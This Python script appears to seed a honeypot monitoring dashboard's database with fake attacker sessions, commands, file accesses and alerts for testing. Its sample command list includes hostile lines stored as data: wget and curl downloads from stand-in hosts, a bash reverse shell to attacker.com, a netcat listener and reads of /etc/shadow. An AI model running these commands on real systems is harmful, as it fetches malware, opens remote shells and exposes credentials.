import sqlite3
import random
import uuid
from datetime import datetime, timedelta
from database import DatabaseManager
import json

class SeedDataGenerator:
    def __init__(self):
        self.db = DatabaseManager()
        self.fake_ips = [
            '192.168.1.100', '10.0.0.50', '172.16.0.25', '203.0.113.10',
            '198.51.100.20', '93.184.216.34', '185.199.108.153', '140.82.113.4',
            '172.217.14.142', '52.85.83.228', '13.107.42.14', '104.16.123.96'
        ]
        
        self.fake_usernames = [
            'admin', 'root', 'user', 'guest', 'test', 'administrator',
            'oracle', 'postgres', 'mysql', 'ubuntu', 'centos', 'debian',
            'jenkins', 'git', 'ftp', 'apache', 'nginx', 'redis'
        ]
        
        self.common_commands = [
            'ls -la', 'pwd', 'whoami', 'id', 'uname -a', 'ps aux', 'top',
            'netstat -an', 'ifconfig', 'cat /etc/passwd', 'cat /etc/shadow',
            'history', 'df -h', 'free -m', 'mount', 'lsof', 'ss -tulpn',
            'find / -name "*.conf" 2>/dev/null', 'grep -r "password" /etc/',
            'crontab -l', 'sudo -l', 'chmod 777 /tmp', 'wget http://malicious.com/shell.sh',
            'curl -O http://evil.com/backdoor.py', 'python -c "import os; os.system(\'/bin/bash\')"',
            'nc -lvp 4444', 'nmap -sS localhost', '/bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1'
        ]
        
        self.file_accesses = [
            '/etc/passwd', '/etc/shadow', '/etc/hosts', '/etc/ssh/sshd_config',
            '/var/log/auth.log', '/var/log/syslog', '/home/user/.bash_history',
            '/root/.ssh/id_rsa', '/etc/crontab', '/var/www/html/index.php',
            '/opt/backup.tar.gz', '/tmp/exploit.sh', '/usr/bin/sudo'
        ]
        
        self.countries = [
            'United States', 'China', 'Russia', 'Germany', 'France',
            'Brazil', 'India', 'United Kingdom', 'Canada', 'Australia',
            'Netherlands', 'Japan', 'South Korea', 'Turkey', 'Ukraine'
        ]
    
    def generate_sessions(self, count=50):
        """Generate fake attacker sessions"""
        print(f"🌱 Generating {count} fake attacker sessions...")
        
        sessions_created = 0
        
        for i in range(count):
            try:
                session_id = str(uuid.uuid4())
                ip_address = random.choice(self.fake_ips)
                username = random.choice(self.fake_usernames)
                
                # Random start time within last 30 days
                days_ago = random.randint(1, 30)
                hours_ago = random.randint(0, 23)
                minutes_ago = random.randint(0, 59)
                
                start_time = datetime.now() - timedelta(
                    days=days_ago, 
                    hours=hours_ago, 
                    minutes=minutes_ago
                )
                
                # Random session duration (1-60 minutes)
                session_duration = random.randint(60, 3600)  # 1-60 minutes in seconds
                end_time = start_time + timedelta(seconds=session_duration)
                
                # Create connection record
                success = self.db.log_connection(session_id, ip_address, username)
                
                if success:
                    # Update with end time and duration
                    with self.db.get_connection() as conn:
                        conn.execute('''
                            UPDATE connections 
                            SET start_time = ?, end_time = ?, duration = ?, status = 'ended',
                                country = ?
                            WHERE session_id = ?
                        ''', (start_time, end_time, session_duration, random.choice(self.countries), session_id))
                    
                    # Generate commands for this session
                    self.generate_commands_for_session(session_id, start_time, end_time)
                    
                    # Generate file accesses
                    self.generate_file_accesses_for_session(session_id, start_time, end_time)
                    
                    # Generate system events
                    self.generate_system_events_for_session(session_id, start_time, username, ip_address)
                    
                    sessions_created += 1
                    
                    if (i + 1) % 10 == 0:
                        print(f"  Created {i + 1}/{count} sessions...")
                        
            except Exception as e:
                print(f"Error creating session {i}: {e}")
                continue
        
        print(f"✅ Successfully created {sessions_created} fake sessions")
        return sessions_created
    
    def generate_commands_for_session(self, session_id, start_time, end_time):
        """Generate commands for a session"""
        # Random number of commands (5-50 per session)
        num_commands = random.randint(5, 50)
        
        session_duration = (end_time - start_time).total_seconds()
        
        for i in range(num_commands):
            # Random command timestamp within session duration
            random_offset = random.randint(0, int(session_duration))
            command_time = start_time + timedelta(seconds=random_offset)
            
            command = random.choice(self.common_commands)
            response_length = random.randint(50, 2000)
            
            with self.db.get_connection() as conn:
                conn.execute('''
                    INSERT INTO commands (session_id, command, timestamp, response_length)
                    VALUES (?, ?, ?, ?)
                ''', (session_id, command, command_time, response_length))
    
    def generate_file_accesses_for_session(self, session_id, start_time, end_time):
        """Generate file accesses for a session"""
        # Random number of file accesses (0-10 per session)
        num_accesses = random.randint(0, 10)
        
        session_duration = (end_time - start_time).total_seconds()
        
        for i in range(num_accesses):
            random_offset = random.randint(0, int(session_duration))
            access_time = start_time + timedelta(seconds=random_offset)
            
            filename = random.choice(self.file_accesses)
            access_type = random.choice(['read', 'write', 'execute', 'delete'])
            file_size = random.randint(0, 100000)
            
            # Generate fake file content for some files
            if access_type == 'read' and random.random() > 0.5:
                file_content = f"Fake content for {filename}\nGenerated at {access_time}"
            else:
                file_content = ""
            
            with self.db.get_connection() as conn:
                conn.execute('''
                    INSERT INTO files (session_id, filename, file_content, file_size, 
                                     access_type, timestamp)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (session_id, filename, file_content.encode(), file_size, access_type, access_time))
    
    def generate_system_events_for_session(self, session_id, start_time, username, ip_address):
        """Generate system events for a session"""
        events = [
            ('login_attempt', f'Login attempt: {username}@{ip_address}', 'warning'),
            ('privilege_escalation', f'Privilege escalation attempt by {username}', 'critical'),
            ('suspicious_activity', f'Suspicious network activity from {ip_address}', 'warning'),
            ('file_access', f'Sensitive file access by {username}', 'high'),
            ('command_injection', f'Command injection attempt from {ip_address}', 'critical')
        ]
        
        # Generate 1-5 events per session
        num_events = random.randint(1, 5)
        selected_events = random.sample(events, min(num_events, len(events)))
        
        for event_type, description, severity in selected_events:
            event_time = start_time + timedelta(seconds=random.randint(0, 3600))
            
            metadata = json.dumps({
                'source_ip': ip_address,
                'username': username,
                'automated': True,
                'confidence': random.uniform(0.7, 1.0)
            })
            
            with self.db.get_connection() as conn:
                conn.execute('''
                    INSERT INTO system_events (event_type, session_id, description, 
                                             severity, timestamp, metadata)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (event_type, session_id, description, severity, event_time, metadata))
    
    def generate_ip_geolocation_data(self):
        """Generate fake IP geolocation data"""
        print("🌍 Generating IP geolocation data...")
        
        cities = [
            ('New York', 'US', 40.7128, -74.0060, 'Verizon'),
            ('London', 'GB', 51.5074, -0.1278, 'BT Group'),
            ('Moscow', 'RU', 55.7558, 37.6173, 'Rostelecom'),
            ('Beijing', 'CN', 39.9042, 116.4074, 'China Telecom'),
            ('Berlin', 'DE', 52.5200, 13.4050, 'Deutsche Telekom'),
            ('Tokyo', 'JP', 35.6762, 139.6503, 'NTT Communications'),
            ('Sydney', 'AU', -33.8688, 151.2093, 'Telstra'),
            ('Toronto', 'CA', 43.6511, -79.3470, 'Rogers Communications'),
            ('Mumbai', 'IN', 19.0760, 72.8777, 'Bharti Airtel'),
            ('São Paulo', 'BR', -23.5505, -46.6333, 'Vivo S.A.')
        ]
        
        for ip in self.fake_ips:
            city_data = random.choice(cities)
            city, country_code, lat, lng, isp = city_data
            
            with self.db.get_connection() as conn:
                conn.execute('''
                    INSERT OR REPLACE INTO ip_geolocation 
                    (ip_address, country, country_code, city, latitude, longitude, isp)
                    VALUES (?, ?, ?, ?, ?, ?, ?)
                ''', (ip, self.countries[hash(country_code) % len(self.countries)], 
                      country_code, city, lat, lng, isp))
        
        print("✅ IP geolocation data generated")
    
    def generate_all_fake_data(self, session_count=100):
        """Generate all types of fake data"""
        print("🚀 Starting fake data generation...")
        
        try:
            # Initialize database first
            self.db.init_db()
            
            # Generate IP geolocation data
            self.generate_ip_geolocation_data()
            
            # Generate sessions with commands, files, and events
            sessions_created = self.generate_sessions(session_count)
            
            # Update connection counts
            with self.db.get_connection() as conn:
                conn.execute('''
                    UPDATE connections 
                    SET commands_count = (
                        SELECT COUNT(*) FROM commands 
                        WHERE commands.session_id = connections.session_id
                    )
                    WHERE commands_count = 0
                ''')
            
            print(f"\n📊 Fake Data Generation Summary:")
            print(f"  Sessions created: {sessions_created}")
            print(f"  Total connections: {self.db.get_total_connections()}")
            print(f"  Total commands: {self.db.get_total_commands()}")
            print(f"  Total file accesses: {self.db.get_total_file_accesses()}")
            
            print("\n✅ Fake data generation completed successfully!")
            
        except Exception as e:
            print(f"❌ Error during data generation: {e}")
            raise

def main():
    """Main function to run seed data generation"""
    generator = SeedDataGenerator()
    
    # Generate fake data with 50 sessions by default
    generator.generate_all_fake_data(session_count=50)
    
    print("\n🎯 You can now run the monitoring dashboard to see the fake data!")
    print("   Run: python web_monitor.py")

if __name__ == "__main__":
    main()